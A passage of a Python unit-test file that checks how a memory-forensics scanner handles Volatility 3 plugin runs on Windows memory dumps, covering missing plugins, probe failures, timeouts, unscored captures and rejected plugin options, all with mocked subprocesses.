        dump = self.workspace / "dumps" / "catalog.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), self._probe_patch(["windows.info", "windows.pslist"]), mock.patch.object(
            machine_scan.subprocess,
            "Popen",
            side_effect=AssertionError("Popen must not run when required plugins are missing"),
        ):
            result, _emitter, _ctx = self.run_scan({"memory_dump_path": str(dump)})
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertIn("windows.malfind", memory["reason"])
        self.assertEqual(memory["missing_required_plugins"], ["windows.malfind"])
        self.assertEqual(memory["feature_plugins"], ["windows.pslist", "windows.malfind"])
        self.assertEqual(memory["coverage"]["plugin_completeness"], 0.0)
        self.assertEqual(memory["coverage"]["model_feature_completeness"], 0.0)
        statuses = {item["name"]: item for item in memory["plugin_statuses"]}
        self.assertEqual(statuses["windows.malfind"]["status"], "unavailable")
        self.assertTrue(statuses["windows.malfind"]["required"])
        self.assertEqual(memory["memory_catalog"]["discovered_count"], 2)
        self.assertEqual(
            [item["name"] for item in result["artifacts"]], ["scan_report.json"]
        )
        self.assertEqual(result["unavailable_sources"][0]["source"], "memory")
        self.assert_report_consistent(result)

    def test_probe_failure_is_reported_before_running_image(self):
        dump = self.workspace / "dumps" / "probe-fail.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), mock.patch.object(
            machine_scan,
            "_volatility_probe",
            side_effect=RuntimeError("catalog unavailable"),
        ), mock.patch.object(
            machine_scan.subprocess,
            "Popen",
            side_effect=AssertionError("Popen must not run when the probe fails"),
        ):
            result, _emitter, _ctx = self.run_scan({"memory_dump_path": str(dump)})
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertIn("could not list its plugins", memory["reason"])
        self.assertIn("catalog unavailable", memory["reason"])
        self.assertEqual(
            [item["name"] for item in result["artifacts"]], ["scan_report.json"]
        )
        self.assertEqual(result["unavailable_sources"][0]["source"], "memory")
        self.assert_report_consistent(result)

    def test_memory_python_script_error_and_configurable_timeout_are_reported(self):
        dump = self.workspace / "dumps" / "timeout.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW-MEMORY-IMAGE")
        with mock.patch.object(
            machine_scan,
            "_volatility_binary",
            side_effect=RuntimeError("Volatility 3 script 'vol.py' requires a real Python interpreter"),
        ):
            result, _emitter, _ctx = self.run_scan({"memory_dump_path": str(dump)})
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertIn("requires a real Python interpreter", memory["reason"])

        calls: list[dict] = []

        def fake_run(vol_path, vol_prefix, dump_path, plugin, timeout=300, **kwargs):
            calls.append({"plugin": plugin, "timeout": timeout, "kwargs": kwargs})
            if plugin == "windows.info":
                return [{"Variable": "Kernel", "Value": "x"}]
            if plugin == "windows.pslist":
                return [{"PID": 4, "PPID": 0, "Threads": 2, "Handles": 4}]
            if plugin == "windows.malfind":
                return []
            raise AssertionError(f"unexpected plugin {plugin}")

        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), self._probe_patch(), mock.patch.object(
            machine_scan, "_run_volatility", side_effect=fake_run
        ):
            result, _emitter, _ctx = self.run_scan(
                {"memory_dump_path": str(dump), "memory_timeout_seconds": 900}
            )
        self.assertEqual(
            [call["plugin"] for call in calls],
            ["windows.info", "windows.pslist", "windows.malfind"],
        )
        self.assertEqual([call["timeout"] for call in calls], [900, 900, 900])
        self.assertTrue(all(callable(call["kwargs"].get("heartbeat")) for call in calls))
        self.assertTrue(result["memory"]["available"])
        self.assertEqual(result["memory"]["model"]["version"], "memory-test-partial")

        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), self._probe_patch(), mock.patch.object(
            machine_scan,
            "_run_volatility",
            side_effect=RuntimeError(
                "timed out after 900 seconds waiting for Volatility; the image may be "
                "large or symbol resolution may be slow. The image was not scored."
            ),
        ):
            result, _emitter, _ctx = self.run_scan(
                {"memory_dump_path": str(dump), "memory_timeout_seconds": 900}
            )
        memory = result["memory"]
        self.assertFalse(memory["available"])
        self.assertIn("Volatility windows.info failed", memory["reason"])
        self.assertIn("timed out after 900 seconds", memory["reason"])
        self.assertEqual(result["unavailable_sources"][0]["source"], "memory")
        self.assertEqual(
            [item["name"] for item in result["artifacts"]], ["scan_report.json"]
        )

    def test_memory_without_matching_active_model_is_unscored_but_recorded(self):
        dump = self.workspace / "dumps" / "nomodel.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW")
        pslist = [{"PID": 4, "PPID": 0, "Threads": 2, "Handles": 3}]
        empty_db = create_db(self.workspace / "empty-registry.db")
        fake = FakeVolatilityPopen(
            plugin_responder({
                "windows.info": b'[{"Variable":"Kernel","Value":"x"}]',
                "windows.pslist": json.dumps(pslist).encode(),
                "windows.malfind": b"[]",
            })
        )
        with mock.patch.object(
            machine_scan, "_volatility_binary", return_value=("vol.exe", [])
        ), self._probe_patch(), mock.patch.object(
            machine_scan.subprocess, "Popen", side_effect=fake
        ):
            result, _emitter, _ctx = self.run_scan(
                {"memory_dump_path": str(dump)}, db_path=empty_db
            )
        memory = result["memory"]
        self.assertTrue(memory["available"])
        self.assertIsNone(memory["verdict"])
        self.assertIsNone(memory["risk_score"])
        self.assertEqual(memory["processes_scanned"], 1)
        self.assertEqual(memory["malfind_regions"], 0)
        self.assertEqual(memory["injected_processes"], 0)
        self.assertTrue(
            any(
                "No active Memory model matches the 10-feature partial (pslist+malfind) schema" in warning
                for warning in memory["warnings"]
            )
        )
        self.assertIn("the capture was not scored", memory["summary"])
        self.assertEqual(memory["flags"], [])
        self.assertEqual(result["model_meta"], {})
        self.assertEqual([item["name"] for item in result["artifacts"]], [
            "memory_info.vol.json",
            "memory_pslist.vol.json",
            "memory_malfind.vol.json",
            "memory_features.json",
            "scan_report.json",
        ])
        self.assert_all_artifacts_hashed(result)
        self.assert_report_consistent(result)

    def test_invalid_memory_profile_and_optional_plugins_are_rejected(self):
        dump = self.workspace / "dumps" / "invalid.raw"
        dump.parent.mkdir(parents=True, exist_ok=True)
        dump.write_bytes(b"RAW")
        cases = [
            (
                {"memory_dump_path": str(dump), "memory_profile": "slow"},
                "Unsupported memory plugin profile",
            ),
            (
                {"memory_dump_path": str(dump), "memory_optional_plugins": ["windows.pslist"]},
                "Unsupported optional memory plugin",
            ),
            (
                {"memory_dump_path": str(dump), "memory_optional_plugins": ["windows.yarascan"]},
                "Unsupported optional memory plugin",
            ),
            (
                {"memory_dump_path": str(dump), "memory_optional_plugins": "windows.netscan"},
                "must be a JSON list",
            ),
        ]
        for payload, expected in cases:
            with self.subTest(payload=payload):
                with self.assertRaises(JobError) as context:
                    self.run_scan(payload)
                self.assertIn(expected, str(context.exception))


if __name__ == "__main__":
    unittest.main()
